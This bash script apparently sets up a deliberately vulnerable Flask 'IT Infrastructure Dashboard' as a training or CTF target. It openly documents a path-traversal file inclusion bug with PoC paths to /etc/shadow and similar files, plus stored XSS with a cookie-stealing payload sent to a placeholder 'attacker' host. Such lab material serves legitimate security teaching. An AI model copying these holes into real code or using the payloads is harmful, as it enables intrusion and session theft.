#!/usr/bin/env bash
# =============================================================================
# webappscript.sh — IT Infrastructure Dashboard
# Set      : Apache HTTP Server Set
# Port     : 8080
# Service  : infra-dashboard.service
# Stack    : Python 3 / Flask / SQLite
#
# Vulnerabilities embedded:
#   [Server-Side] Local File Inclusion (LFI)
#     Endpoint : GET /help?resource=<path>
#     Vector   : The 'resource' parameter is concatenated directly onto the
#                docs/ base path without any sanitisation. An attacker can
#                traverse out of the docs directory and read arbitrary files.
#     PoC      : /help?resource=../../../etc/passwd
#                /help?resource=../../../proc/self/environ
#
#   [Client-Side] Stored XSS
#     Endpoint : POST /events  →  GET /events
#     Vector   : The 'host', 'event_type', and 'description' form fields are
#                persisted to SQLite and then rendered back into the event log
#                table using markupsafe.Markup(), which explicitly bypasses
#                Jinja2's HTML auto-escaping. Any JavaScript injected via
#                the submission form executes in every visitor's browser.
#     PoC      : description = <script>fetch('http://attacker/?c='+document.cookie)</script>
#
# OS       : Ubuntu 22.04 LTS
# Log      : /var/log/infra-dashboard-setup.log
# =============================================================================

set -euo pipefail

# ── Variables ─────────────────────────────────────────────────────────────────
APP_NAME="infra-dashboard"
APP_PORT=8080
APP_DIR="/opt/${APP_NAME}"
SERVICE_FILE="/etc/systemd/system/${APP_NAME}.service"
LOG_FILE="/var/log/${APP_NAME}-setup.log"

exec > >(tee -a "${LOG_FILE}") 2>&1
echo "[$(date '+%F %T')] ===== ${APP_NAME} Setup Started ====="

[[ $EUID -ne 0 ]] && { echo "[ERROR] Run as root."; exit 1; }

export DEBIAN_FRONTEND=noninteractive

# ── Step 1 : Install Python & Flask ──────────────────────────────────────────
echo "[*] Installing Python3 and Flask..."
apt-get update -qq
apt-get install -y -qq python3 python3-pip
pip3 install flask

# ── Step 2 : Create application directory structure ───────────────────────────
echo "[*] Creating application directory structure at ${APP_DIR}..."
mkdir -p "${APP_DIR}"/{templates,static,docs,data}

# ── Step 3 : Seed documentation files (used by LFI endpoint) ─────────────────
cat > "${APP_DIR}/docs/overview.html" << 'DOC'
<h3>System Overview</h3>
<p>This dashboard provides real-time visibility into all infrastructure nodes
across the corporate network. Use the navigation bar to access host inventory,
the event log, and configuration documentation.</p>
<p>For support, contact the IT Operations team on the internal helpdesk portal.</p>
DOC

cat > "${APP_DIR}/docs/hosts.html" << 'DOC'
<h3>Host Inventory Management</h3>
<p>All registered hosts are displayed in the Hosts view with their current
status, IP address, and last-seen timestamp.</p>
<p>Status badges: <b>online</b> (green), <b>warning</b> (amber), <b>offline</b> (red).</p>
DOC

cat > "${APP_DIR}/docs/network.html" << 'DOC'
<h3>Network Topology</h3>
<p>The network diagram shows all active subnets, VLANs, and interconnects.
Core infrastructure subnets: 10.0.0.0/24 (servers), 10.0.1.0/24 (workstations),
10.0.2.0/24 (DMZ), 10.0.3.0/24 (management).</p>
DOC

# ── Step 4 : Write Flask application ─────────────────────────────────────────
echo "[*] Writing Flask application (app.py)..."

# NOTE: Heredoc delimiter is quoted ('PYAPP') to prevent bash from expanding
# any $variables or backticks inside the Python source code.
cat > "${APP_DIR}/app.py" << 'PYAPP'
#!/usr/bin/env python3
"""
IT Infrastructure Dashboard — Internal Operations Tool
"""

import os
import sqlite3
from flask import (
    Flask, request, render_template_string,
    redirect, url_for, g
)
from markupsafe import Markup

app = Flask(__name__)

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DB_PATH  = os.path.join(BASE_DIR, 'data', 'events.db')
DOCS_DIR = os.path.join(BASE_DIR, 'docs')

# ─────────────────────────────────────────────────────────────────────────────
# Database helpers
# ─────────────────────────────────────────────────────────────────────────────
def get_db():
    db = getattr(g, '_db', None)
    if db is None:
        db = g._db = sqlite3.connect(DB_PATH)
        db.row_factory = sqlite3.Row
    return db

@app.teardown_appcontext
def close_db(exc):
    db = getattr(g, '_db', None)
    if db is not None:
        db.close()

def init_db():
    os.makedirs(os.path.dirname(DB_PATH), exist_ok=True)
    conn = sqlite3.connect(DB_PATH)
    conn.execute('''
        CREATE TABLE IF NOT EXISTS events (
            id          INTEGER PRIMARY KEY AUTOINCREMENT,
            host        TEXT NOT NULL,
            event_type  TEXT NOT NULL,
            description TEXT NOT NULL,
            ts          DATETIME DEFAULT CURRENT_TIMESTAMP
        )
    ''')
    conn.execute('''
        CREATE TABLE IF NOT EXISTS hosts (
            id       INTEGER PRIMARY KEY AUTOINCREMENT,
            hostname TEXT,
            ip       TEXT,
            status   TEXT DEFAULT "online"
        )
    ''')
    if conn.execute('SELECT COUNT(*) FROM hosts').fetchone()[0] == 0:
        conn.executemany(
            'INSERT INTO hosts (hostname, ip, status) VALUES (?,?,?)', [
            ('dc01.corp.local',        '10.0.0.1',  'online'),
            ('fileserver.corp.local',  '10.0.0.5',  'online'),
            ('webserver01.corp.local', '10.0.0.10', 'online'),
            ('dbserver01.corp.local',  '10.0.0.20', 'warning'),
            ('backup01.corp.local',    '10.0.0.30', 'offline'),
        ])
    if conn.execute('SELECT COUNT(*) FROM events').fetchone()[0] == 0:
        conn.executemany(
            'INSERT INTO events (host, event_type, description) VALUES (?,?,?)', [
            ('dc01.corp.local',        'INFO',    'Domain controller heartbeat OK'),
            ('webserver01.corp.local', 'WARNING', 'High CPU usage detected — 85%'),
            ('dbserver01.corp.local',  'ERROR',   'Disk usage above 90% on /var/lib'),
        ])
    conn.commit()
    conn.close()


# ─────────────────────────────────────────────────────────────────────────────
# Shared base layout
# ─────────────────────────────────────────────────────────────────────────────
BASE = '''<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>IT Infrastructure Dashboard | Corp Internal</title>
  <style>
    *{box-sizing:border-box;margin:0;padding:0}
    body{font-family:Arial,sans-serif;background:#1a1a2e;color:#e0e0e0;min-height:100vh}
    .topbar{background:#16213e;padding:12px 24px;display:flex;align-items:center;
            justify-content:space-between;border-bottom:2px solid #0f3460}
    .topbar h1{font-size:17px;color:#e94560;letter-spacing:1px}
    .topbar span{font-size:12px;color:#888}
    nav{background:#0f3460;padding:8px 24px;display:flex;gap:16px}
    nav a{color:#a0aec0;text-decoration:none;font-size:13px;padding:4px 10px;
          border-radius:3px;transition:background .2s}
    nav a:hover{background:#e94560;color:#fff}
    .wrap{padding:24px;max-width:1100px;margin:0 auto}
    .card{background:#16213e;border:1px solid #0f3460;border-radius:5px;
          padding:20px;margin-bottom:20px}
    .card h2{font-size:14px;color:#e94560;margin-bottom:12px;
             border-bottom:1px solid #0f3460;padding-bottom:7px}
    table{width:100%;border-collapse:collapse;font-size:13px}
    th{background:#0f3460;padding:7px 9px;text-align:left;color:#a0aec0}
    td{padding:6px 9px;border-bottom:1px solid #0f3460}
    tr:hover td{background:#1e2a4a}
    .b{padding:2px 7px;border-radius:3px;font-size:11px;font-weight:bold}
    .b-on {background:#1a4731;color:#48bb78}
    .b-wa {background:#4a3728;color:#ed8936}
    .b-off{background:#4a2828;color:#fc8181}
    .b-inf{background:#1a3050;color:#63b3ed}
    .b-err{background:#4a2828;color:#fc8181}
    .b-wrn{background:#4a3728;color:#ed8936}
    input,textarea,select{background:#0f3460;color:#e0e0e0;
      border:1px solid #2d3748;padding:7px;border-radius:4px;
      width:100%;font-size:13px;margin-top:3px}
    button{background:#e94560;color:#fff;border:none;padding:7px 16px;
           border-radius:4px;cursor:pointer;font-size:13px;margin-top:8px}
    button:hover{background:#c73652}
    label{font-size:12px;color:#a0aec0;display:block;margin-top:10px}
    .doc-box{background:#0f3460;padding:14px;border-radius:4px;
             font-size:13px;line-height:1.7;color:#c0c0c0;
             white-space:pre-wrap;word-break:break-all}
    .footer{text-align:center;padding:14px;color:#4a5568;font-size:11px;
            border-top:1px solid #0f3460;margin-top:20px}
  </style>
</head>
<body>
<div class="topbar">
  <h1>&#9670; IT Infrastructure Dashboard</h1>
  <span>Corp Internal &bull; IT Operations &bull; Confidential</span>
</div>
<nav>
  <a href="/">Dashboard</a>
  <a href="/hosts">Hosts</a>
  <a href="/events">Event Log</a>
  <a href="/help?resource=overview">Docs</a>
</nav>
<div class="wrap">
  BODY_PLACEHOLDER
</div>
<div class="footer">IT Operations Dashboard &mdash; Internal Use Only &mdash;
Unauthorised Access Prohibited</div>
</body>
</html>'''


def render(body):
    return render_template_string(BASE.replace('BODY_PLACEHOLDER', body))


# ─────────────────────────────────────────────────────────────────────────────
# Route: Dashboard (/)
# ─────────────────────────────────────────────────────────────────────────────
@app.route('/')
def index():
    db     = get_db()
    hosts  = db.execute('SELECT * FROM hosts').fetchall()
    events = db.execute('SELECT * FROM events ORDER BY id DESC LIMIT 5').fetchall()
    online  = sum(1 for h in hosts if h['status'] == 'online')
    warning = sum(1 for h in hosts if h['status'] == 'warning')
    offline = sum(1 for h in hosts if h['status'] == 'offline')

    ev_rows = ''.join(
        f'<tr>'
        f'<td>{e["id"]}</td>'
        f'<td>{e["host"]}</td>'
        f'<td><span class="b b-inf">{e["event_type"]}</span></td>'
        f'<td>{e["description"]}</td>'
        f'<td>{e["ts"]}</td>'
        f'</tr>'
        for e in events
    )

    body = f'''
    <div class="card">
      <h2>System Summary</h2>
      <table>
        <tr><th>Metric</th><th>Value</th></tr>
        <tr><td>Hosts Online</td>
            <td><span class="b b-on">{online}</span></td></tr>
        <tr><td>Hosts Warning</td>
            <td><span class="b b-wa">{warning}</span></td></tr>
        <tr><td>Hosts Offline</td>
            <td><span class="b b-off">{offline}</span></td></tr>
        <tr><td>Total Managed Hosts</td>
            <td>{len(hosts)}</td></tr>
      </table>
    </div>
    <div class="card">
      <h2>Recent Events</h2>
      <table>
        <tr><th>#</th><th>Host</th><th>Type</th>
            <th>Description</th><th>Timestamp</th></tr>
        {ev_rows}
      </table>
    </div>'''
    return render(body)


# ─────────────────────────────────────────────────────────────────────────────
# Route: Host Inventory (/hosts)
# ─────────────────────────────────────────────────────────────────────────────
@app.route('/hosts')
def hosts():
    db  = get_db()
    all_hosts = db.execute('SELECT * FROM hosts').fetchall()
    rows = ''.join(
        f'<tr>'
        f'<td>{h["id"]}</td>'
        f'<td>{h["hostname"]}</td>'
        f'<td>{h["ip"]}</td>'
        f'<td><span class="b b-{h["status"][:2]}">{h["status"]}</span></td>'
        f'</tr>'
        for h in all_hosts
    )
    body = f'''
    <div class="card">
      <h2>Host Inventory</h2>
      <table>
        <tr><th>ID</th><th>Hostname</th><th>IP Address</th><th>Status</th></tr>
        {rows}
      </table>
    </div>'''
    return render(body)


# ─────────────────────────────────────────────────────────────────────────────
# Route: Event Log (/events)
#
# VULNERABILITY — Stored XSS
#   The 'host', 'event_type', and 'description' POST parameters are written
#   to SQLite and then read back and wrapped in markupsafe.Markup() before
#   being inserted into the template. Markup() signals to Jinja2 that the
#   content is already safe, suppressing HTML auto-escaping. Any HTML or
#   JavaScript in the stored data is rendered verbatim in every browser
#   that loads this page.
#
#   Attack flow:
#     1. Attacker submits:  description = <script>...</script>
#     2. Server stores it unmodified in SQLite
#     3. Every subsequent GET /events renders the script tag, executing it
#        in the victim's browser session
# ─────────────────────────────────────────────────────────────────────────────
@app.route('/events', methods=['GET', 'POST'])
def events():
    db = get_db()

    if request.method == 'POST':
        host  = request.form.get('host',        '').strip()
        etype = request.form.get('event_type',  'INFO').strip()
        desc  = request.form.get('description', '').strip()
        if host and desc:
            db.execute(
                'INSERT INTO events (host, event_type, description) VALUES (?,?,?)',
                (host, etype, desc)
            )
            db.commit()
        return redirect(url_for('events'))

    all_events = db.execute('SELECT * FROM events ORDER BY id DESC').fetchall()

    # !! Stored XSS — Markup() bypasses Jinja2 HTML auto-escaping !!
    rows_html = Markup(''.join(
        f'<tr>'
        f'<td>{e["id"]}</td>'
        f'<td>{e["host"]}</td>'
        f'<td><span class="b b-inf">{e["event_type"]}</span></td>'
        f'<td>{e["description"]}</td>'
        f'<td>{e["ts"]}</td>'
        f'</tr>'
        for e in all_events
    ))

    body = f'''
    <div class="card">
      <h2>Log Network Event</h2>
      <form method="POST" action="/events">
        <label>Source Host</label>
        <input type="text" name="host"
               placeholder="e.g. server01.corp.local" required>
        <label>Event Type</label>
        <select name="event_type">
          <option value="INFO">INFO</option>
          <option value="WARNING">WARNING</option>
          <option value="ERROR">ERROR</option>
        </select>
        <label>Description</label>
        <textarea name="description" rows="3"
                  placeholder="Describe the event..." required></textarea>
        <button type="submit">Submit Event</button>
      </form>
    </div>
    <div class="card">
      <h2>Event Log</h2>
      <table>
        <tr><th>#</th><th>Host</th><th>Type</th>
            <th>Description</th><th>Timestamp</th></tr>
        {rows_html}
      </table>
    </div>'''
    return render(body)


# ─────────────────────────────────────────────────────────────────────────────
# Route: Documentation (/help)
#
# VULNERABILITY — Local File Inclusion (LFI)
#   The 'resource' GET parameter is appended directly to the DOCS_DIR base
#   path with no sanitisation, no path normalisation, and no allowlist check.
#   An attacker can supply '../' sequences to traverse out of the docs/
#   directory and open any file that the process user has permission to read.
#
#   Attack flow:
#     GET /help?resource=../../../etc/passwd
#     → open('/opt/infra-dashboard/docs/../../../etc/passwd')
#     → resolves to /etc/passwd at OS level
#     → file contents rendered verbatim in the response body
#
#   Further targets (running as root):
#     /help?resource=../../../etc/shadow
#     /help?resource=../../../root/.bash_history
#     /help?resource=../../../opt/apache2/conf/httpd.conf
#     /help?resource=../../../proc/self/environ
# ─────────────────────────────────────────────────────────────────────────────
@app.route('/help')
def help_page():
    resource  = request.args.get('resource', 'overview')

    # !! LFI — no path sanitisation !!
    file_path = DOCS_DIR + '/' + resource

    try:
        with open(file_path, 'r', errors='replace') as fh:
            raw = fh.read()
        # Rendered as Markup so HTML in legitimate doc files displays correctly —
        # and also means file contents are returned verbatim (including binary-
        # looking data after errors='replace' substitution)
        doc_html = Markup(f'<div class="doc-box">{raw}</div>')
    except PermissionError:
        doc_html = Markup('<p style="color:#fc8181">Permission denied.</p>')
    except FileNotFoundError:
        doc_html = Markup(
            '<p style="color:#888">Document not found. '
            'Available pages: overview, hosts, network</p>'
        )
    except Exception as exc:
        doc_html = Markup(f'<p style="color:#fc8181">Error: {exc}</p>')

    nav = ' &nbsp;|&nbsp; '.join(
        f'<a href="/help?resource={p}" style="color:#63b3ed">{p}</a>'
        for p in ['overview', 'hosts', 'network']
    )
    body = f'''
    <div class="card">
      <h2>Documentation</h2>
      <p style="font-size:12px;color:#a0aec0;margin-bottom:10px">
        Pages: {nav}
      </p>
      {doc_html}
    </div>'''
    return render(body)


# ─────────────────────────────────────────────────────────────────────────────
if __name__ == '__main__':
    init_db()
    app.run(host='0.0.0.0', port=8080, debug=False)
PYAPP

# ── Step 5 : Initialise SQLite database ──────────────────────────────────────
echo "[*] Initialising database..."
python3 << 'INITDB'
import sqlite3, os

DB_PATH = '/opt/infra-dashboard/data/events.db'
os.makedirs(os.path.dirname(DB_PATH), exist_ok=True)

conn = sqlite3.connect(DB_PATH)
conn.execute('''CREATE TABLE IF NOT EXISTS events (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    host TEXT NOT NULL, event_type TEXT NOT NULL,
    description TEXT NOT NULL,
    ts DATETIME DEFAULT CURRENT_TIMESTAMP)''')
conn.execute('''CREATE TABLE IF NOT EXISTS hosts (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    hostname TEXT, ip TEXT,
    status TEXT DEFAULT "online")''')

if conn.execute('SELECT COUNT(*) FROM hosts').fetchone()[0] == 0:
    conn.executemany(
        'INSERT INTO hosts (hostname, ip, status) VALUES (?,?,?)', [
        ('dc01.corp.local',        '10.0.0.1',  'online'),
        ('fileserver.corp.local',  '10.0.0.5',  'online'),
        ('webserver01.corp.local', '10.0.0.10', 'online'),
        ('dbserver01.corp.local',  '10.0.0.20', 'warning'),
        ('backup01.corp.local',    '10.0.0.30', 'offline'),
    ])

if conn.execute('SELECT COUNT(*) FROM events').fetchone()[0] == 0:
    conn.executemany(
        'INSERT INTO events (host, event_type, description) VALUES (?,?,?)', [
        ('dc01.corp.local',        'INFO',    'Domain controller heartbeat OK'),
        ('webserver01.corp.local', 'WARNING', 'High CPU usage detected — 85%'),
        ('dbserver01.corp.local',  'ERROR',   'Disk usage above 90% on /var/lib'),
    ])

conn.commit()
conn.close()
print('[OK] Database initialised.')
INITDB

# ── Step 6 : Set permissions ──────────────────────────────────────────────────
chmod -R 755 "${APP_DIR}"
chown -R root:root "${APP_DIR}"

# ── Step 7 : Create systemd service ──────────────────────────────────────────
echo "[*] Creating systemd unit: ${APP_NAME}.service"

cat > "${SERVICE_FILE}" << UNIT
[Unit]
Description=Infrastructure Monitoring Dashboard
Documentation=https://corp.internal/it/dashboard
After=network.target
Wants=network.target

[Service]
Type=simple
WorkingDirectory=${APP_DIR}
ExecStart=/usr/bin/python3 ${APP_DIR}/app.py
Restart=on-failure
RestartSec=5
StandardOutput=journal
StandardError=journal

[Install]
WantedBy=multi-user.target
UNIT

# ── Step 8 : Enable and start ─────────────────────────────────────────────────
echo "[*] Enabling and starting ${APP_NAME}.service..."
systemctl daemon-reload
systemctl enable "${APP_NAME}.service" --quiet
systemctl start  "${APP_NAME}.service"
sleep 3

# ── Step 9 : Verify and report ────────────────────────────────────────────────
if systemctl is-active --quiet "${APP_NAME}.service"; then
    echo ""
    echo "============================================================"
    echo "  SERVICE NAME : ${APP_NAME}.service"
    echo "  PORT         : ${APP_PORT}"
    echo "  URL          : http://localhost:${APP_PORT}"
    echo "  STATUS       : $(systemctl is-active ${APP_NAME}.service)"
    echo "============================================================"
else
    echo "[ERROR] Service failed to start."
    journalctl -u "${APP_NAME}.service" -n 30 --no-pager 2>/dev/null || true
    exit 1
fi
